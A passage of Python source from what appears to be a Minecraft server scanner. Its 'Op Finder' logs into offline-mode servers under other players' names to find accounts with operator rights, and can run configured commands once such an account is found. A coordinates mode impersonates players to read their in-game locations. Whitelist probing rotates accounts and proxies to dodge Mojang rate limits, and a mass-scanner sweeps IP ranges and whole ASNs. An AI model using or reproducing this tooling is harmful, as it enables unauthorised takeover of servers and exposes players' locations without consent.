                return finish(False, "Server is full")
            batch_size = min(free_slots, OP_FINDER_MAX_PARALLEL)
        else:
            batch_size = 1
        batch_size = max(1, int(batch_size))

        def probe(name, check_auth=False):
            return _op_probe(
                host, port, name, protocol,
                commands=norm_commands,
                claim_commands=claim_commands,
                cancel_event=cancel_event,
                want_coords=want_coords,
                check_auth=check_auth)

        # First join must succeed; a disconnect here means the server is
        # refusing us (whitelist, ban, throttle, online-mode, etc.).
        first = valid_names[0]
        first_res = probe(first, check_auth=not want_coords)
        outcome = first_res["outcome"]
        first_reason = first_res.get("message", "")
        first_whitelisted = (
            outcome == "disconnect" and _op_is_whitelist_reason(first_reason))
        results[first] = outcome
        result(first, outcome, first_reason)
        success_outcomes = ("coords",) if want_coords else ("op", "no_op")
        if outcome not in success_outcomes and not first_whitelisted:
            reason = first_reason or "Disconnected"
            if outcome == "online":
                note_online_mode()
                return finish(
                    False, "Server requires Mojang authentication "
                    "(not a cracked server)")
            if outcome == "auth_plugin":
                return finish(
                    False, reason or "Auth plugin detected; Op Finder stopped")
            return finish(False, reason)
        if first_whitelisted:
            status(f"{first}: {first_reason or 'whitelisted'}")
        if outcome == "op" and stop_on_op:
            return finish(True)

        if total == 1:
            return finish(True)

        throttle_stage = 0       # 0 none, 1 5s, 2 15s
        throttle_delay = 0.0
        last_attempt_end = time.monotonic()

        def retry_sequential(name):
            nonlocal throttle_stage, throttle_delay, last_attempt_end
            while True:
                if throttle_delay > 0:
                    wait = max(
                        0.0,
                        last_attempt_end + throttle_delay -
                        time.monotonic())
                    if wait > 0:
                        status(
                            f"Waiting {throttle_delay:g}s between joins")
                        sleep(wait)
                attempt = probe(name)
                last_attempt_end = time.monotonic()
                out = attempt["outcome"]
                if out == "throttled":
                    if throttle_stage >= 2:
                        reason = attempt.get("message") or "throttled"
                        raise RuntimeError(
                            "Server kept throttling connections after "
                            f"5s and 15s retries ({reason})")
                    throttle_stage += 1
                    throttle_delay = OP_FINDER_THROTTLE_DELAYS[
                        throttle_stage - 1]
                    status(
                        "Server throttled connections; switching to "
                        f"{throttle_delay:g}s between joins")
                    continue
                return attempt

        # Second join after a slight pause, specifically to detect Paper's
        # connection throttle before opening parallel batches.
        second = valid_names[1]
        sleep(OP_FINDER_SETTLE_DELAY + OP_FINDER_SECOND_JOIN_DELAY)
        second_res = retry_sequential(second)
        second_out = second_res["outcome"]
        results[second] = second_out
        result(second, second_out, second_res.get("message", ""))
        if second_out == "op" and stop_on_op:
            return finish(True)
        if second_out == "online":
            note_online_mode()
            return finish(
                False, "Server requires Mojang authentication "
                "(not a cracked server)")
        if second_out in ("disconnect", "error"):
            # The first join worked; a later kick is name-specific or
            # transient, so keep testing the rest.
            status(
                f"{second}: {second_res.get('message') or second_out}")
        sleep(OP_FINDER_SETTLE_DELAY)

        remaining = valid_names[2:]
        retry_queue = []
        index = 0
        while index < len(remaining) or retry_queue:
            if throttle_delay > 0:
                # Sequential paced mode after throttling.
                name = (retry_queue.pop(0) if retry_queue
                        else remaining[index])
                if not retry_queue:
                    index += 1
                attempt = retry_sequential(name)
                out = attempt["outcome"]
                results[name] = out
                result(name, out, attempt.get("message", ""))
                if out == "op" and stop_on_op:
                    return finish(True)
                if out == "online":
                    note_online_mode()
                    return finish(
                        False,
                        "Server requires Mojang authentication "
                        "(not a cracked server)")
                if out in ("disconnect", "error"):
                    status(f"{name}: {attempt.get('message') or out}")
                sleep(OP_FINDER_SETTLE_DELAY)
                continue

            batch = remaining[index:index + batch_size]
            index += len(batch)
            if not batch:
                break
            status(f"Joining {len(batch)} name(s) in parallel")
            done_queue = queue.Queue()

            def worker(batch_name):
                try:
                    attempt = probe(batch_name)
                except Exception as exc:
                    attempt = {
                        "outcome": "error",
                        "message": display_text(str(exc), 300),
                    }
                done_queue.put((batch_name, attempt))

            for batch_name in batch:
                threading.Thread(
                    target=worker, args=(batch_name,), daemon=True).start()

            throttled = []
            aborted = None
            for _ in range(len(batch)):
                name, attempt = done_queue.get()
                out = attempt["outcome"]
                if out == "cancelled":
                    continue
                if out == "throttled":
                    throttled.append(name)
                    continue
                if (out == "op" and stop_on_op and norm_commands
                        and not attempt.get("first_op", False)):
                    # Another op found the account that is running the
                    # configured commands; wait for that probe to finish so
                    # its command list is not cut off by process exit.
                    continue
                results[name] = out
                result(name, out, attempt.get("message", ""))
                if out == "op" and stop_on_op:
                    if cancel_event is not None:
                        cancel_event.set()
                    return finish(True)
                if out == "online":
                    note_online_mode()
                    aborted = (
                        "Server requires Mojang authentication "
                        "(not a cracked server)")
                elif out in ("disconnect", "error"):
                    status(f"{name}: {attempt.get('message') or out}")
            last_attempt_end = time.monotonic()
            if aborted:
                return finish(False, aborted)
            if throttled:
                throttle_stage = 1
                throttle_delay = OP_FINDER_THROTTLE_DELAYS[0]
                status(
                    "Server throttled connections; switching to "
                    f"{throttle_delay:g}s between joins")
                retry_queue.extend(throttled)
                # Keep retry order deterministic.
                retry_queue.extend(remaining[index:])
                index = len(remaining)
                sleep(OP_FINDER_SETTLE_DELAY)
                continue
            sleep(OP_FINDER_SETTLE_DELAY)
        return finish(True)
    except InterruptedError:
        return finish(False, "Stopped")
    except Exception as exc:
        return finish(False, display_text(str(exc) or "Op Finder failed", 300))


def find_coords(host, port, names, on_status=None, on_result=None,
                stop_event=None):
    """Log in as each seen name and report its initial player coordinates."""
    return find_ops(
        host, port, names, on_status=on_status, on_result=on_result,
        stop_event=stop_event, stop_on_op=False, commands=None,
        want_coords=True)


def whitelist_velocity_message(message):
    """True for kicks/messages that identify a Velocity proxy backend."""
    low = (message or "").lower()
    return (
        "velocity:player_info" in low
        or "no data was forwarded by the proxy" in low
        or "behind a velocity" in low
        or "velocity proxy" in low
        or "velocity forwarding" in low
    )


def whitelist_login_transient(message):
    """True for startup/maintenance/reconnect kicks, which prove nothing."""
    low = (message or "").lower()
    return any(marker in low for marker in (
        "starting", "reconnect", "restart", "maintenance",
        "try again", "not ready", "loading"))


def whitelist_login_showed_offline(message):
    """True when a whitelist probe message proves the server accepted an
    offline-mode (no Mojang auth) login: Login Success without encryption,
    a decision kick without encryption, or a progressed login-plugin /
    configuration stage without encryption. Auth rejections, throttles,
    timeouts, version mismatches, and startup/reconnect kicks never carry
    the marker."""
    if whitelist_login_transient(message):
        return False
    if whitelist_velocity_message(message):
        # A Velocity backend being offline does not prove the public front is
        # offline-mode, and direct joins are blocked by the proxy anyway.
        return False
    low = (message or "").lower()
    return ("[offline-mode" in low
            or "offline login accepted" in low)


def whitelist_login_rate_limited(message):
    """True when the whitelist probe could not authenticate because Mojang
    rate-limited the sessionserver. Such a result must not change the stored
    whitelist verdict.

    Require Mojang context so unrelated server throttling/kick text that
    happens to say "rate limited" is not mistaken for an auth rate limit.
    """
    low = (message or "").lower()
    if "mojang" in low and ("rate limit" in low or "rate-limit" in low):
        return True
    return bool(re.search(r"mojang join failed: http (403|429)", low))


def _probe_whitelist_entry(entry, account, proxy=None,
                           skip_mojang_throttle=False):
    ip = entry.get("ip")
    if not ip:
        return None, "Missing IP"
    try:
        host, port = split_host_port(ip)
    except ValueError as exc:
        return None, str(exc)
    protocol = sanitize_protocol(entry.get("protocol"))
    version_hint = entry.get("version", "") or ""
    stored_mode = None
    try:
        stored_mode = stored_cracked_verdict(ip)
    except Exception:
        stored_mode = None
    details = {}
    result, message = whitelist_login_probe(
        host, port, account=account, protocol=protocol, proxy=proxy,
        version_hint=version_hint, details=details,
        skip_mojang_throttle=skip_mojang_throttle)
    # The login handshake is authoritative about the server's mode; stored
    # cracked state can be stale, so correct it in either direction.
    online_mode = bool(details.get("online_mode"))
    offline_accepted = whitelist_login_showed_offline(message)
    if online_mode:
        try:
            if stored_mode is not False:
                update_server_cracked(
                    ip, "No",
                    "ONLINE-MODE (Encryption Request during whitelist check)")
        except Exception:
            pass
        try:
            if isinstance(entry, dict):
                entry["online_mode"] = True
        except Exception:
            pass
    elif offline_accepted:
        # The server let an offline login through: by definition cracked,
        # even when the status-ping heuristic said otherwise.  Record it in
        # servers.db and flag the entry so result tables refresh the live row.
        try:
            record_cracked_server(ip, "CRACKED (offline login accepted during whitelist check)")
        except Exception:
            pass
        try:
            if isinstance(entry, dict):
                entry["offline_accepted"] = True
        except Exception:
            pass
    elif whitelist_login_transient(message):
        # A startup/reconnect/maintenance kick is inconclusive; clear any
        # previous cracked label instead of guessing in either direction.
        try:
            unset_server_cracked(ip)
        except Exception:
            pass
        try:
            if isinstance(entry, dict):
                entry["cracked_unset"] = True
        except Exception:
            pass
    return result, message

def whitelist_result_label(result, message):
    if result is True:
        base = "Whitelisted"
    elif result is False:
        base = "Not Whitelisted"
    else:
        base = "Unknown"
    detail = display_text(message or "")
    if whitelist_velocity_message(message or detail):
        base = "Velocity"
    if not detail:
        return base
    # Preserve modloader warnings (e.g. NeoForge) past the truncation limit.
    warnings = []
    for m in re.finditer(r"\[(?:WARNING:[^\]]*|NEOFORGE[^\]]*|FORGE[^\]]*|MODDED[^\]]*)\]", detail, re.IGNORECASE):
        warnings.append(m.group(0))
    for w in warnings:
        detail = detail.replace(w, "").strip()
    detail = re.sub(r"\s{2,}", " ", detail).strip()
    if base == "Not Whitelisted" and detail.lower().startswith("not whitelisted"):
        detail = detail[len("Not Whitelisted"):].strip()
        if detail.startswith(":"):
            detail = detail[1:].strip()
        if detail.startswith("(") and detail.endswith(")"):
            detail = detail[1:-1].strip()
    if len(detail) > 90:
        detail = detail[:87] + "..."
    label = f"{base}: {detail}" if detail else base
    if warnings:
        warn_suffix = " ".join(dict.fromkeys(warnings))
        if warn_suffix.lower() not in label.lower():
            label = f"{label} {warn_suffix}"
    return label

def redact_probe_names(text, name=None, uuid=None):
    """Replace the probe account's name with "[name]" and its UUID with
    "[uuid]" wherever they appear.

    A server sees the account name in Login Start and can quote it back in
    kick/disconnect text. Nothing else about the text is changed.
    """
    s = text or ""
    for tok, repl in ((name, "[name]"), (uuid, "[uuid]")):
        t = str(tok or "").strip()
        if len(t) >= 3:
            try:
                s = re.sub(re.escape(t), repl, s, flags=re.IGNORECASE)
            except Exception:
                continue
    return s

def whitelist_db_label(result, message, name=None, uuid=None):
    """Whitelist label stored in servers.db.

    Same text as the live label (whitelist_result_label), with the probe
    account's name replaced by "[name]" and its UUID by "[uuid]".
    """
    return redact_probe_names(whitelist_result_label(result, message), name, uuid)

def log_whitelist_probe(entry, result, message, account=None, scrub=None):
    account = account if isinstance(account, dict) else {}
    name = account.get("name", "")
    uuid = account.get("uuid", "")
    if isinstance(scrub, (list, tuple)) and len(scrub) == 2:
        name = scrub[0] or name
        uuid = scrub[1] or uuid
    # Offline (no-account) probes log in as OFFLINE_PROBE_NAME; redact that
    # too, but leave the log's account field empty when no account was used.
    redact_name = name or OFFLINE_PROBE_NAME
    account_name = "[name]" if name else ""
    try:
        ts = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
        ip = entry.get("ip", "")
        protocol = sanitize_protocol(entry.get("protocol"), "")
        version = display_text(entry.get("version", ""), MAX_VERSION_CHARS)
        token_source = account.get("token_source", "")
        if result is True:
            status = "WHITELIST"
        elif result is False:
            status = ("VELOCITY" if whitelist_velocity_message(message)
                      else "NOT_WHITELISTED")
        else:
            status = "UNKNOWN"
        body = redact_probe_names(minecraft_text_component_to_plain(message or ""),
                                   redact_name, uuid)
        body = display_text(body, 500)
        line = (
            f"{ts} | {ip} | protocol={protocol} | version={version} | "
            f"account={account_name} | token={token_source} | {status} | "
            f"{body}\n"
        )
        with _WHITELIST_LOG_LOCK:
            with open(WHITELIST_LOG_FILE, "a", encoding="utf-8") as f:
                f.write(line)
    except Exception:
        pass
    if whitelist_login_rate_limited(message):
        # Mojang rate-limited the auth attempt: this says nothing about the
        # server's whitelist, so leave the stored verdict untouched.
        return
    try:
        update_server_whitelist(entry.get("ip", ""), whitelist_db_label(result, message, redact_name, uuid))
    except Exception:
        pass

def open_whitelist_log_file(parent=None):
    try:
        if not os.path.exists(WHITELIST_LOG_FILE):
            with open(WHITELIST_LOG_FILE, "w", encoding="utf-8") as f:
                f.write("")
        if os.name == "nt":
            os.startfile(os.path.abspath(WHITELIST_LOG_FILE))
        else:
            q_info(parent, "Whitelist Log", os.path.abspath(WHITELIST_LOG_FILE))
    except Exception as exc:
        if parent is not None:
            q_error(parent, "Whitelist Log", f"Could not open log: {exc}")

def check_selected_whitelist(parent, tree, progress_cb=None):
    """Manually probe the currently selected result rows.

    Cracked (offline-mode) servers are checked without any Minecraft account;
    online-mode servers rotate across all stored accounts for Mojang auth.
    (Qt port: identical logic, QMessageBox via qt_helpers.)

    progress_cb(done, total), when given, runs on the GUI thread per tick.
    Returns the number of queued entries.
    """
    account = None
    selected = tree.selection()
    if not selected:
        q_info(parent, "Check Whitelist", "Select one or more server rows first.")
        return 0
    columns = list(tree["columns"])
    if "whitelist" not in columns:
        q_info(parent, "Check Whitelist", "This result view has no whitelist column.")
        return 0
    entries = []
    for iid in selected:
        values = tree.item(iid, "values")
        row = dict(zip(columns, values))
        if row.get("ip"):
            protocol = row.get("protocol")
            if protocol in (None, ""):
                # Result tables don't carry a protocol column, so look it up
                # (memory cache, then history DB) instead of making the
                # whitelist probe discover it with an extra connection.
                try:
                    protocol = _cached_protocol(row["ip"])
                except Exception:
                    protocol = None
                if protocol is None:
                    protocol = _stored_protocol(row["ip"])
            entries.append({"ip": row["ip"],
                            "version": row.get("version", ""),
                            "protocol": protocol})
            tree.set(iid, "whitelist", "Queued")
    if not entries:
        return 0
    def on_update(entry, result, message):
        label = whitelist_result_label(result, message)
        ip = entry.get("ip")
        cracked = bool(entry.get("offline_accepted"))
        for iid in tree.get_children(""):
            vals = tree.item(iid, "values")
            if vals and vals[columns.index("ip")] == ip:
                def _apply(i=iid, v=label, c=cracked):
                    tree.set(i, "whitelist", v)
                    if c and "cracked" in columns:
                        tree.set(i, "cracked", "Yes")
                parent.after(0, _apply)
                break
    def progress(done, total):
        def ui(d=done, t=total):
            setattr(parent, "_whitelist_manual_status", f"Whitelist check: {d}/{t}")
            if progress_cb is not None:
                try:
                    progress_cb(d, t)
                except Exception:
                    pass
        parent.after(0, ui)
    run_whitelist_verifier_async(entries, account, on_update, progress_cb=progress)
    return len(entries)

def check_selected_cracked(parent, tree):
    """Manually probe the currently selected result rows for offline-mode.
    (Qt port: identical logic, QMessageBox via qt_helpers.)"""
    selected = tree.selection()
    if not selected:
        q_info(parent, "Check Cracked", "Select one or more server rows first.")
        return
    columns = list(tree["columns"])
    if "cracked" not in columns:
        q_info(parent, "Check Cracked", "This result view has no cracked column.")
        return
    entries = []
    for iid in selected:
        values = tree.item(iid, "values")
        row = dict(zip(columns, values))
        if row.get("ip"):
            entries.append({"ip": row["ip"]})
            tree.set(iid, "cracked", "Queued")
    if not entries:
        return
    def on_update(entry, result, message, already_known):
        if already_known or result is True:
            label = "Yes"
        elif result is False:
            label = "No"
        else:
            label = "Unknown"
        ip = entry.get("ip")
        for iid in tree.get_children(""):
            vals = tree.item(iid, "values")
            if vals and vals[columns.index("ip")] == ip:
                parent.after(0, lambda i=iid, v=label: tree.set(i, "cracked", v))
                break
    def progress(done, total):
        try:
            if hasattr(parent, "set_status"):
                parent.after(0, lambda d=done, t=total: parent.set_status(f"Cracked check: {d}/{t}"))
        except Exception:
            pass
    run_cracked_verifier_async(entries, on_update, progress_cb=progress)

def _probe_with_refresh_retry(entry, account, proxy=None):
    """Probe once, plus a token refresh retry on the second 10-minute limit.

    Returns ``(result, message, account_used, rate_limited, retried)``.
    The refresh retry is attempted only when ``mark_account_rate_limited``
    reports the second 10-minute escalation. A failed retry leaves the
    account on its 10-minute cooldown.
    """
    try:
        result, message = _probe_whitelist_entry(
            entry, account, proxy=proxy)
    except Exception as exc:
        return None, str(exc), account, False, False
    if not whitelist_login_rate_limited(message):
        return result, message, account, False, False
    action = mark_account_rate_limited(account)
    if action != "refresh":
        return result, message, account, True, False
    refreshed = refresh_account_for_immediate_retry(account)
    if not refreshed:
        return result, message, account, True, False
    try:
        result, message = _probe_whitelist_entry(
            entry, refreshed, proxy=proxy, skip_mojang_throttle=True)
    except Exception as exc:
        return None, str(exc), refreshed, False, True
    if whitelist_login_rate_limited(message):
        mark_account_rate_limited(refreshed)
        return result, message, refreshed, True, True
    reset_account_rate_limit_streak(refreshed)
    return result, message, refreshed, False, True


def probe_whitelist_entry_with_accounts(entry, account=None, stop_event=None):
    """Probe one server, rotating accounts and honoring cooldowns.

    Returns ``(result, message, account_used)``. ``account`` is only a
    fallback when no stored accounts are available. When every candidate
    account is rate-limited, this waits for the cooldown to expire; if
    ``stop_event`` is set during that wait it returns the last result.
    """
    pool = get_all_mc_accounts() or ([account] if account else [])
    usable = [a for a in pool if a and a.get("access_token")]
    tried = set()
    rate_hits = 0
    account_used = None
    result, message = None, ""
    if not usable:
        result, message, _acct, _rate, _retried = _probe_with_refresh_retry(
            entry, None)
        return result, message, None
    while stop_event is None or not stop_event.is_set():
        # Blocks while every untried account is on its rate-limit cooldown,
        # which is normal with a single stored account.
        ready = wait_for_whitelist_account(
            usable, tried, stop_event=stop_event)
        if not ready:
            break
        acct = next_mc_account(ready)
        if acct is None:
            break
        key = _account_key(acct)
        if key in tried:
            break
        tried.add(key)
        result, message, account_used, rate_limited, retried = (
            _probe_with_refresh_retry(entry, acct))
        used_key = _account_key(account_used) if account_used else key
        if retried and account_used:
            usable = [account_used if _account_key(a) == key else a
                      for a in usable]
        if used_key and used_key != key:
            tried.discard(key)
            tried.add(used_key)
        if rate_limited:
            rate_hits += 1
            # One account, or a second rate limit for this server: leave the
            # stored verdict alone.
            if rate_hits >= 2 or len(usable) <= 1:
                break
            continue
        reset_account_rate_limit_streak(account_used or acct)
        if _is_token_auth_failure(message) and len(tried) < len(usable):
            continue
        break
    return result, message, account_used


def run_whitelist_verifier_async(entries, account, callback, progress_cb=None, workers=None):
    """Whitelist probes: cracked answers fast, online-mode keeps its delay.

    Cracked (offline-mode) servers accept the account-style Login Start
    without Mojang auth, so they run fully parallel with no throttle. Only
    online-mode servers take the Mojang path, which reserves a slot with the
    20-second per-account and 10-second global Mojang throttles. A Mojang
    403/429 rate limit is retried with a different stored account; if the
    only account is rate-limited, or a second account is also rate-limited,
    the server keeps its previous verdict.

    There is no active account: each entry takes the next stored account in
    rotation (the passed account is only a fallback when storage is empty).
    """
    # Proxy mode: route through working proxies and rotate accounts in parallel.
    if _WHITELIST_USE_PROXIES:
        proxies = get_working_proxies()
        accounts = get_all_mc_accounts() or [a for a in [account] if a]
        if proxies and (accounts or True):
            def adapted(entry, result, message, acc=None, proxy=None):
                callback(entry, result, message)
            run_bulk_whitelist_verifier_async(entries, accounts, proxies, adapted, progress_cb=progress_cb, workers=workers)
            return
    if not entries:
        return
    total = len(entries)
    try:
        max_workers = int(workers) if workers else 0
    except Exception:
        max_workers = 0
    if max_workers < 1:
        max_workers = max(1, min(WHITELIST_VERIFY_WORKERS, total))
    lock = threading.Lock()
    counter = {"done": 0}

    def _one(entry):
        result, message, account_used = probe_whitelist_entry_with_accounts(
            entry, account)
        log_whitelist_probe(entry, result, message, account=account_used)
        try:
            callback(entry, result, message)
        except Exception:
            pass
        with lock:
            counter["done"] += 1
            done = counter["done"]
        if progress_cb:
            try:
                progress_cb(done, total)
            except Exception:
                pass

    def run():
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = [executor.submit(_one, entry) for entry in entries]
            for fut in as_completed(futures):
                try:
                    fut.result()
                except Exception:
                    pass

    threading.Thread(target=run, daemon=True).start()

def _is_token_auth_failure(message):
    """True when a whitelist probe failed because the account token was
    rejected by Mojang and could not be refreshed — i.e. the token is bad and
    should be excluded from the rest of the scan."""
    low = (message or "").lower()
    if "auth/session failed" in low:
        return True
    if "session token rejected" in low:
        return True
    if "invalid session" in low or "unverified_username" in low:
        return True
    return bool(re.search(r"mojang join failed: http 401", low))

def run_bulk_whitelist_verifier_async(entries, accounts, proxies, callback, progress_cb=None, workers=None):
    """
    Run whitelist probes in parallel, cycling through accounts and proxies to
    avoid rate limiting. Parallelism is bounded by the number of working proxies
    (one probe connection per proxy). Each probe uses a different account on a
    rotating basis so no single account gets hammered by Mojang's sessionserver.
    When a probe fails with a Mojang 401/403 token rejection, that token is
    excluded for the rest of the scan and the SAME server is retried with a
    different token.
    callback(entry, result, message, account, proxy) invoked from worker threads.
    """
    usable = [p for p in (proxies or []) if p.get("working") is not False]
    working_proxies = [p for p in usable if p.get("working") is True]
    if not working_proxies:
        working_proxies = usable  # no pre-test needed; untested proxies are used as-is
    accounts = [a for a in (accounts or []) if a and a.get("access_token")]
    if not accounts or not entries:
        return
    total = len(entries)
    if workers is None or workers < 1:
        workers = max(1, len(working_proxies)) if working_proxies else WHITELIST_VERIFY_WORKERS
    lock = threading.Lock()
    counter = {"done": 0}
    excluded = set()            # account keys rejected by Mojang -> skip for rest of scan
    account_lock = threading.Lock()
    account_counter = {"idx": 0}

    def _next_account(local_tried):
        """Pick the next usable account, skipping bad tokens, accounts already
        tried for this server, and accounts in a rate-limit cooldown.

        If every remaining candidate is cooling down, sleep until the first
        one becomes available. Returns None only when no candidate is left.
        """
        while True:
            with account_lock:
                n = len(accounts)
                if not n:
                    return None
                candidates = []
                for i in range(n):
                    acc = accounts[(account_counter["idx"] + i) % n]
                    key = _account_key(acc)
                    if key in excluded or key in local_tried:
                        continue
                    candidates.append((i, acc))
                if not candidates:
                    return None
                remaining = [(i, acc, account_rate_limit_remaining(acc))
                             for i, acc in candidates]
                ready = [(i, acc) for i, acc, left in remaining if left <= 0]
                if ready:
                    offset, acc = ready[0]
                    account_counter["idx"] = (
                        account_counter["idx"] + offset + 1) % n
                    return acc
                delay = min(left for _, _, left in remaining)
            time.sleep(max(0.05, delay))

    def worker_loop(worker_id):
        proxy = working_proxies[worker_id % len(working_proxies)] if working_proxies else None
        for idx in range(worker_id, total, workers):
            entry = entries[idx]
            account_used = None
            result, message = None, ""
            local_tried = set()
            rate_hits = 0
            rate_message = ""
            if not accounts:
                # No tokens at all: offline (cracked) servers still resolve
                # without Mojang auth; online-mode hits report missing auth.
                try:
                    result, message = _probe_whitelist_entry(entry, None, proxy=proxy)
                except Exception as exc:
                    result, message = None, str(exc)
            else:
                while True:
                    account = _next_account(local_tried)
                    if account is None:
                        if rate_message:
                            result, message = None, rate_message
                        elif result is None:
                            result, message = None, "No usable tokens left (all excluded for auth failure)"
                        break
                    key = _account_key(account)
                    local_tried.add(key)
                    account_used = account
                    result, message, account_used, rate_limited, retried = (
                        _probe_with_refresh_retry(
                            entry, account, proxy=proxy))
                    used_key = (_account_key(account_used)
                                if account_used else key)
                    if retried and account_used:
                        with account_lock:
                            for i, acc in enumerate(accounts):
                                if _account_key(acc) == key:
                                    accounts[i] = dict(account_used)
                                    break
                    if used_key and used_key != key:
                        local_tried.discard(key)
                        local_tried.add(used_key)
                    if rate_limited:
                        # Mojang rate-limited this account. Put it on a
                        # cooldown so other servers use a different account;
                        # when every account is cooling the next selection
                        # sleeps until one is available again.
                        rate_hits += 1
                        rate_message = message
                        if rate_hits >= 2 or len(accounts) <= 1:
                            break
                        continue
                    reset_account_rate_limit_streak(account_used or account)
                    if _is_token_auth_failure(message):
                        # token is bad for Mojang auth -> exclude it and retry this
                        # same server with a different token.
                        with account_lock:
                            excluded.add(used_key or key)
                        continue
                    break
            log_whitelist_probe(entry, result, message, account=account_used,
                                scrub=((account_used or {}).get("name"),
                                       (account_used or {}).get("uuid")))
            try:
                callback(entry, result, message, account_used, proxy)
            except Exception:
                pass
            with lock:
                counter["done"] += 1
                done = counter["done"]
            if progress_cb:
                try:
                    progress_cb(done, total)
                except Exception:
                    pass

    def run():
        try:
            with ThreadPoolExecutor(max_workers=workers) as executor:
                futures = [executor.submit(worker_loop, i) for i in range(workers)]
                for fut in as_completed(futures):
                    fut.result()
        except Exception:
            pass

    if entries:
        threading.Thread(target=run, daemon=True).start()

def run_status_scan_async(servers, callback, progress_cb=None, proxy=None, workers=400):
    """
    Ping a list of server strings ('ip:port') in parallel to find live hosts.
    Uses the real IP by default, or routes through a single proxy if provided.
    callback(server, result_dict_or_None) per completed host; progress_cb(done, total).
    """
    if not servers:
        return
    total = len(servers)
    lock = threading.Lock()
    counter = {"done": 0}

    def run():
        with ThreadPoolExecutor(max_workers=max(1, min(workers, total))) as executor:
            futures = [executor.submit(_status_scan_worker, s, proxy) for s in servers]
            for fut in as_completed(futures):
                try:
                    server, result = fut.result()
                except Exception:
                    server, result = "", None
                try:
                    callback(server, result)
                except Exception:
                    pass
                with lock:
                    counter["done"] += 1
                    done = counter["done"]
                if progress_cb:
                    try:
                        progress_cb(done, total)
                    except Exception:
                        pass

    threading.Thread(target=run, daemon=True).start()

def _status_scan_worker(server, proxy):
    try:
        return server, ping_server(server, proxy=proxy)
    except Exception:
        return server, None

def parse_ports(text):
    ports = []
    for part in re.split(r"[,\s]+", text.strip()):
        if not part:
            continue
        if "-" in part:
            start, end = part.split("-", 1)
            try:
                start_i, end_i = int(start), int(end)
            except ValueError:
                continue
            for port in range(max(1, start_i), min(65535, end_i) + 1):
                ports.append(port)
        else:
            try:
                port = int(part)
            except ValueError:
                continue
            if 1 <= port <= 65535:
                ports.append(port)
    return list(dict.fromkeys(ports)) or [25565]

def _fetch_asn_prefixes_ripestat(asn_num):
    """IPv4 prefixes announced by an ASN via RIPEstat (no API key needed)."""
    url = ("https://stat.ripe.net/data/announced-prefixes/data.json"
           f"?resource=AS{asn_num}")
    req = urllib.request.Request(url, headers={"User-Agent": "MC-Scanner"})
    with urllib.request.urlopen(req, timeout=15) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    prefixes = []
    for item in ((data.get("data") or {}).get("prefixes") or []):
        prefix = (item or {}).get("prefix")
        if not prefix or ":" in prefix:  # IPv4 only
            continue
        try:
            prefixes.append(str(ipaddress.ip_network(prefix.strip(), strict=False)))
        except ValueError:
            continue
    if not prefixes:
        raise RuntimeError("no IPv4 prefixes in RIPEstat response")
    return prefixes


def _fetch_asn_prefixes_bgpview(asn_num):
    """IPv4 prefixes announced by an ASN via BGPView (fallback source)."""
    url = f"https://api.bgpview.io/asn/{asn_num}/prefixes"
    req = urllib.request.Request(url, headers={"User-Agent": "MC-Scanner"})
    with urllib.request.urlopen(req, timeout=12) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    prefixes = []
    for item in data.get("data", {}).get("ipv4_prefixes", []) or []:
        prefix = item.get("prefix")
        if not prefix:
            continue
        try:
            prefixes.append(str(ipaddress.ip_network(prefix.strip(), strict=False)))
        except ValueError:
            continue
    if not prefixes:
        raise RuntimeError("no IPv4 prefixes in BGPView response")
    return prefixes


def fetch_asn_prefixes(asn):
    match = re.fullmatch(r"(?:AS)?(\d+)", str(asn).strip(), re.IGNORECASE)
    if not match:
        raise ValueError(f"Invalid ASN: {asn}")
    asn_num = match.group(1)
    errors = []
    try:
        return _fetch_asn_prefixes_ripestat(asn_num)
    except Exception as exc:
        errors.append(f"RIPEstat: {exc}")
    try:
        return _fetch_asn_prefixes_bgpview(asn_num)
    except Exception as exc:
        errors.append(f"BGPView: {exc}")
    raise RuntimeError(f"No IPv4 prefixes returned for AS{asn_num} ({'; '.join(errors)})")

def expand_ip_range(start_ip, end_ip, remaining):
    start = ipaddress.ip_address(start_ip.strip())
    end = ipaddress.ip_address(end_ip.strip())
    if start.version != 4 or end.version != 4 or int(end) < int(start):
        return []
    out = []
    current = int(start)
    while current <= int(end) and len(out) < remaining:
        out.append(str(ipaddress.ip_address(current)))
        current += 1
    return out

def expand_scan_targets(target_text, ports, max_hosts=NETWORK_SCAN_MAX_HOSTS):
    hosts = []
    seen = set()

    def add_host(host):
        if len(hosts) >= max_hosts:
            return
        if host not in seen and not _target_is_excluded(host):
            seen.add(host)
            hosts.append(host)

    def add_int_hosts(lo, hi, skip):
        """Emit usable hosts in [lo, hi], jumping over exclude.conf blocks."""
        cur = lo
        while cur <= hi and len(hosts) < max_hosts:
            try:
                cur = _next_allowed_host(cur, hi)
            except Exception:
                pass
            if cur is None or cur > hi:
                break
            if cur not in skip:
                add_host(str(ipaddress.ip_address(cur)))
            cur += 1

    def add_cidr_hosts(spec):
        """Enumerate hosts of a CIDR minus exclude.conf (skipped, not spent).

        Piece boundaries from carving are ordinary hosts; only the user's
        own network/broadcast addresses keep hosts() semantics.
        """
        try:
            net = ipaddress.ip_network(spec, strict=False)
        except ValueError:
            return
        if net.version != 4:
            return
        try:
            subs = subtract_excludes_from_spec(spec)
        except Exception:
            subs = [spec]
        skip = set()
        try:
            if net.num_addresses > 2:
                skip = {int(net.network_address), int(net.broadcast_address)}
        except Exception:
            pass
        for sub in subs or [spec]:
            if len(hosts) >= max_hosts:
                break
            try:
                rng = _spec_int_range(sub)
            except Exception:
                continue
            if rng is None:
                continue
            add_int_hosts(rng[0], rng[1], skip)

    def add_dash_hosts(token):
        """Enumerate a start-end range, jumping over exclude.conf blocks."""
        try:
            rng = _spec_int_range(token)
        except Exception:
            rng = None
        if rng is None:
            return
        add_int_hosts(rng[0], rng[1], set())

    tokens = _split_target_tokens(target_text)

    for token in tokens:
        if len(hosts) >= max_hosts:
            break
        try:
            if re.match(r"^(?:AS)?\d+$", token, re.I):
                for prefix in fetch_asn_prefixes(token):
                    if len(hosts) >= max_hosts:
                        break
                    add_cidr_hosts(prefix)
                continue
            if "-" in token and "/" not in token:
                add_dash_hosts(token)
                continue
            if "/" in token:
                add_cidr_hosts(token)
                continue
            host, explicit_port = split_host_port(token) if ":" in token else (token, None)
            # Hostnames resolve to their IPv4 (masscan/minescan backends
            # already do this; the Python backend used to drop them).
            try:
                ipaddress.ip_address(host)
                ip_str = host
            except ValueError:
                ip_str = socket.gethostbyname(host)
